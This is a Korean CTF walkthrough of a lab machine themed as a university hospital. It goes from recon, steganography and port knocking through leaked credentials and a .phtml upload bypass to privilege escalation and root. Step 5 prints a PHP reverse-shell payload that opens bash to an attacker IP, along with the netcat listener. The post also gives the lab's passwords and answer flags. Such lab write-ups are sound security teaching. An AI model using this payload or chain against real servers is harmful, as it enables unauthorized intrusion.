# Overwrite CTF Walkthrough

Oct 15, 2026 · @woojin

## 개요

(호스트명: overwrite-rebuild, 웹 타이틀: "Overwrite")

**시나리오**: KLOAD대학교병원을 배경으로 한 웹 침투 CTF. 이미지 메타데이터·스테가노그래피·html 주석으로 접수번호를 수집하고, 8080 포트의 숨겨진 게시판에서 탈취한 계정정보로 로그인한 뒤, **파일 업로드 취약점을 통해 리버스 쉘 스크립트를 업로드하여 초기 접근(****`dangjik`****) 권한을 획득**한 후, 설정 백업 파일을 통해 director 계정으로 권한을 상승시키고, 3인 분할 보관된 비밀번호 조각을 모두 모아 root 권한을 획득하는 구조.

**사용 도구**: `netdiscover`, `nmap`, `exiftool`, `steghide`, `ffuf`, `curl`, `nc`, `unzip`, `strings`, `ss`, `find` , `k``n``o``ck` , `.``p``ht``ml`

**획득한 플래그**

| 단계 | 플래그 |
| --- | --- |
| User | `FLAG{39fa70f4b3a76e65}` |
| Root | `FLAG{``8e0469de71f0f3b6``}` |

## 1단계 — 정찰 (Recon)

`netdiscover`로 대역을 스캔해 타겟 IP를 확인한다.

```
sudo netdiscover -r 192.168.16.0
→ [Mac 주소를 이용한 IP 확인]
```

전 포트 스캔(`-A -p-`)으로 서비스와 배너를 확인한다.

```
sudo nmap -A -p- 192.168.16.60

22/tcp   open  ssh   OpenSSH 8.9p1 Ubuntu
80/tcp   open  http  nginx 1.18.0 (Ubuntu), title: "Overwrite"
8080/tcp filtered http-proxy
```

8080은 `filtered`로 떠서 이 시점에는 존재만 확인되고 바로 접근은 불가능했다. 80번 포트의 웹페이지(병원 홈페이지)를 먼저 공략 대상으로 삼는다.

## 2단계 — 초기 정보 수집

웹페이지에 첨부된 이미지들의 메타데이터와 숨김 데이터를 분석해 단서가 되는 "번호"들을 모은다.

**exiftool로 Comment 필드 확인**

```
exiftool /home/kali/<파일이름>
→ Comment: 1차 서류 접수 번호: 42723
```

**페이지 소스 주석 확인**

`/hospital/surgery.html`의 view-source에서 주석을 발견.

```html
<!-- 2차 면접실 안내번호: 37661 (외과 의국 내부 안내용, 게시 후 삭제 요망) -->
```

**steghide로 스테가노그래피 추출**

`hero.jpg`는 exiftool로는 아무 정보도 나오지 않아, 스테가노그래피를 의심하고 `steghide`로 시도한다. 패스프레이즈는 페이지 타이틀인 "Overwrite"에서 착안해 "Knock"을 적용했다.

```
steghide extract -sf <파일이름> -p Knock
→ msg.txt 추출
cat msg.txt
→ 3차 실기 번호: 44179
```

이렇게 모은 세 개의 번호(42723 / 37661 / 44179)는 앞서 여러가지 힌트들을 통해 포트 노킹이라는 걸 인지하게 되어 8080으로 들어가기 위한  노킹을 시도하게 된다.

```
http://[Overwrite IP]:42723
http://[Overwrite IP]:37661
http://[Overwrite IP]:44179
http://[Overwrite IP]:8080 > 8080포트 접속 성공
```

## 3단계 — 8080 웹 서비스 탐색 및 계정정보 획득

guest 계정으로 로그인 시도 후 글쓰기 업로드를 시도&#32;

-> Error 403: "면허 인증 회원만 작성 가능합니다" — guest\_student로는 글쓰기 불가 확인

에러 메세지를 통해 글쓰기 업로드 권한이 없는 걸 알게 되어 자연스럽게 다른 계정을 찾게 됌.&#32;

`ffuf`로 디렉토리/파일을 퍼징한다.

```
ffuf -u http://[Overwrite IP]:8080/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.txt,.html -t 100 -c
```

주요 결과: `login.php`, `board.php`, `post.php`, `backup/`(301), `uploads/`(301), `robots.txt` 등.

**robots.txt에서 비공개 경로 발견**

```
User-agent: *
Disallow: /backup/members.txt
```

`/backup/members.txt`에 접근하면 회원 백업 비밀번호를 확인 가능

&#32;&#32;base64로 인코딩되어 있는 걸 디코딩 하여 백업 비밀번호를 획득 가능

| 계정 | 소속 | Base64 | 디코딩 |
| --- | --- | --- | --- |
| guest\_student | 실습생 | `Z3Vlc3Rfc3R1ZGVudA==` | guest\_student |
| dy.lee | 외과 R2 | `RG95dW4hMDQyNg==` | Doyun!0426 |
| surg.r4 | 외과 R4 | `U3VyZzRAamluNzc=` | Surg4@jin77 |

단, 파일 안내 문구에 따르면 이 비밀번호들은 2026-02 기준 활성 계정의 것으로, 이후 변경·초기화된 계정은 값이 다를 수 있다는 점에 유의해야 한다(실제로 4단계에서 더 최신 임시 비밀번호가 발견됨).

## 4단계 — 추가 정보 노출

3단계에서 찾은 백업 비밀번호로 로그인 시도 후 실패하게 되면 로그인 페이지에 "비밀번호 일괄 초기화 안내" 라는 문구가 뜨게 되고 자연스럽게 클릭을 유도함.

클릭하여 들어가게 되면 게시판(`post.php?id=1`) 글을 확인할 수 있고,  게시글 내 " \<!--  "를 확인하고 View Pagesource 시도시 삭제되지 않은 전산실 내부 주석을 확인할 수 있다.

```html
<!-- 전산실 정리본 /notice/files/.pwreset_D1.bak 점검 종료 후 반드시 삭제할것(미삭제) -->
```

해당 경로로 직접 접근하면 2026-03-13에 일괄 초기화된 더 최신 임시 비밀번호 파일을 확인할 수 있다.

```
http://[Overwrite IP]:8080/notice/files/.pwreset_D1.bak

dy.lee  : Init0313!dy   (미변경 — 적용 여부 미확인)
surg.r4 : Init0313!sr   (→ 본인 재설정 완료, 더 이상 유효하지 않음)
```

두 메모의 날짜를 비교하면 `dy.lee` 계정은 재설정 완료 여부가 불확실하지만 가장 최신 상태인 `Init0313!dy`가 유효할 가능성이 높고, `surg.r4`는 이미 본인이 재설정해 이 값이 더 이상 유효하지 않다고 명시되어 있다. 로그인은 `dy.lee / Init0313!dy`로 성공한다.

## 5단계 — 웹쉘 업로드 및 리버스쉘 획득

글쓰기 권한이 있는 계정으로 접속한 이후 리버스쉘 진입이 가능한 파일을 업로드 시도시, 파일확장자가 달라 업로드가 불가능하다.

게시판 내의 게시글들을 조회하며, 첨부파일의 확장자를 확인한 이후, 변경된 확장자의 리버스쉘을 만들고 업로드한 후 리버스 쉘 진입을 시도한다.

```
vi [임의의 파일명].phtml
<?php exec("bash -c 'bash -i >& /dev/tcp/[공격자 PC IP]/4444 0>&1'"); ?>

> 글쓰기 업로드를 이용하여 phtml 파일을 업로드
```

공격자 머신에서 리스너를 대기시키고,

```
sudo nc -lvnp 4444
```

업로드한 `[``임``의`` 의  ``파``일``명``\]``.phtml`를 클릭해 리버스쉘 연결을 받는다.&#32;

id 와 whoami 로 dangjik 계정을 확인

```
connect to [192.168.16.97] from (UNKNOWN) [192.168.16.60] 51060
uid=1001(dangjik) gid=1001(dangjik) groups=1001(dangjik)
```

`dangjik` 계정(서비스 계정)으로 초기 접근에 성공했다. TTY가 없어 `python3`로 pty를 생성해 정상적인 셸 환경을 확보한다.

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## 6단계 — dangjik 계정을 이용한 user flag 확인 및 권한 상승 dangjik → director 정보 확인

`/home` 디렉토리에서 `dangjik`, `director` 두 계정을 확인한다.

```
ls /home
→ dangjik  director
```

`dangjik`의 홈에는 `user.txt`만 있다. 내용은 수술실 출입·참관 명단이며, 파일 하단에 지워지지 않은 전산실 내부 메모와 User 플래그가 함께 남아있다.

```
cat /home/dangjik/user.txt
...
FLAG{39fa70f4b3a76e65}
```

메모 내용:

> 원본 수술기록은 전산실장(director) 계정으로만 봉인 열람 가능. 서비스 계정(dangjik)으론 접근 불가. 설정 백업(config) 아직 안 지움 — director 계정 정보 들어있으니 배포 전에 반드시 삭제할 것.

이 힌트로 `config.php.bak` 파일을 전체 파일시스템에서 검색한다.

```
find / | grep config.php.bak
→ /var/backups/config.php.bak

cat /var/backups/config.php.bak
$db_user = 'director';
$db_pass = 'ja9b0NoJgIuUxobp';
```

얻은 자격증명으로 `director` 계정으로 전환한다.

```
su director
id / whoami  → director 계정 진입 확인
```

## 7단계 — director 계정 전환 및 vault 분석

`director` 홈에서 `handover.txt`와 `vault` 디렉토리를 확인한다. `handover.txt`는 전산실 인계 메모로, root 접근용 "원본 잠금값"이 3인 분할 보관되어 있다는 내용을 담고 있다.

> 원본 잠금 키는 한 사람이 단독으로 열지 못하도록 세 명이 나눠 보관함. 세 조각이 모두 모여야만 잠금이 풀림. 각 조각에는 \[1/3\], \[2/3\], \[3/3\] 표시가 붙어 있고, 순서대로 이으면 원래 잠금값이 된다.

| 보관자 | 보관 위치 | 힌트 |
| --- | --- | --- |
| 병원장 | vault 폴더의 압축본 | 압축 비번 = 병원 대표번호 뒷자리 |
| 법무실장 | 열람 승인 프로그램(recapprove) | — |
| 전산실장 | 키 관리 서비스(내부 전용) | 토큰 필요 |

`vault` 디렉토리에는 실제로 `archive.zip`과 `recapprove`가 있어, 이 3개 조각을 하나씩 획득해야 한다.

```
cd vault && ls
→ archive.zip  recapprove
```

## 8단계 — root 비밀번호 3조각 획득

### &#91;1/3\] zip 압축 해제

`handover.txt`의 힌트("압축 비번은 늘 쓰시던 그 번호 — 병원 대표번호 뒷자리")에 따라 병원 대표번호 뒷자리 `4782`를 압축 비밀번호로 시도한다.

```
unzip archive.zip
→ 비밀번호 입력: 4782
→ piece1.txt 추출

cat piece1.txt
→ [1/3] tc5f4I
```

### &#91;2/3\] strings로 바이너리 분석

`recapprove`를 `cat`으로 열면 바이너리라 깨진 텍스트만 보인다. 이를 `strings`로 읽어 사람이 읽을 수 있는 문자열만 추출한다.

```
cat recapprove        # 깨진 바이너리 출력
strings recapprove
→ [2/3] OIwf67
```

### &#91;3/3\] 내부 토큰 서비스 공략

세 번째 힌트("키 관리 서비스는 토큰이 있어야 응답함")에 따라 열린 포트를 확인한다.

```
ss -tuln
→ tcp LISTEN 0 5 127.0.0.1:9000 0.0.0.0:*
```

내부 전용 서비스이므로 로컬에서 `curl`로 접근한다.

```
curl http://127.0.0.1:9000/
→ keysvc: try /share

curl http://127.0.0.1:9000/share
→ 403 Forbidden - X-Key-Token 헤더가 필요합니다.
```

`X-Key-Token`이라는 이름을 단서로 파일시스템에서 해당 이름을 가진 파일을 찾는다.

```
find / -name "*X-Key-Token*" 2>/dev/null
→ /home/director/.X-Key-Token

cat /home/director/.X-Key-Token
→ 4dd1a98f3f08f8a55ee4a90c
```

획득한 토큰을 헤더에 담아 재요청한다.

```
curl -s -H "X-Key-Token: 4dd1a98f3f08f8a55ee4a90c" http://127.0.0.1:9000/share

> 2ipWvj2UELXjMwR1a 인코딩 된 비밀번호 값을 획득
```

handover.txt에 "전산실 서비스 응답은 전산실 표준 인코딩 그대로임"이라는 힌트가 있어, 이 문자열이 base58로 인코딩되어 있음을 알 수 있다. 디코딩하면 세 번째 조각을 얻는다.

```
2ipWvj2UELXjMwR1a --(base58 decode)-->  [3/3] 4tCucq
```

### 세 조각 결합

&#91;1/3\], \[2/3\], \[3/3\] 순서대로 이어 붙이면 root 비밀번호가 완성된다.

```
> su root로 root 계정 접속
tc5f4I + OIwf67 + 4tCucq  =  tc5f4IOIwf674tCucq
# id 와 whoami를 통해 root 계정인 걸 확인 가능함.

cd /root
cat root.txt
> FLAG{8e0469de71f0f3b6}
```

## 정리

1. **정찰**: nmap으로 22/80/8080(filtered) 확인
2. **정보 수집**: exiftool, HTML 주석, steghide로 "번호" 단서 3종 수집 → 포트 노킹에 사용해 8080 접속 성공
3. **8080 공략**: guest 계정으로 로그인 후 업로드 시도 → 권한 없음(403) 확인 → ffuf로 디렉토리 퍼징 → robots.txt의 Disallow 경로에서 base64 계정정보 유출
4. **추가 정보 노출**: 유출된 계정으로 로그인 실패 → "비밀번호 일괄 초기화 안내" 클릭 → post.php 주석 → .pwreset\_D1.bak에서 더 최신 임시 비밀번호 확보, dy.lee 로그인 성공
5. **초기 침투**: 게시글 첨부파일로 허용 확장자 확인 → 해당 확장자(.phtml)로 리버스쉘 제작·업로드 → dangjik 권한 획득, User 플래그
6. **권한 상승 1**: 전산실 메모 힌트 → config.php.bak 검색 → director 계정 탈취
7. **권한 상승 2**: handover.txt의 3인 분할 보관 구조 파악 → vault 디렉토리(archive.zip, recapprove) 확인
8. **root 플래그 획득**: zip 암호 해제, strings, 토큰 기반 내부 API 호출(base58 디코딩)로 조각 3개 모두 획득 → root 비밀번호 조합 → Root 플래그 확보

**배운 점**: 이 박스는 한 단계의 결과가 다음 단계의 접근 방법(계정, 경로, 인코딩 방식)을 알려주는 체인 구조였다. 숨겨진 "번호"들이 포트가 아니라 포트 노킹 시퀀스였다는 점, 업로드 시 서버가 허용하는 확장자를 다른 게시글에서 역으로 확인해 우회했다는 점처럼 단서를 다른 각도로 재해석해야 풀리는 구간이 많았다. 또한 "삭제 예정"이라 적힌 주석이나 백업 파일이 실제로는 삭제되지 않고 남아있는 점을 계속 활용하는 패턴이 반복되었고, robots.txt의 Disallow가 보안 설정이 아니라 오히려 존재를 알려주는 지도 역할을 한다는 점도 핵심 교훈이다.
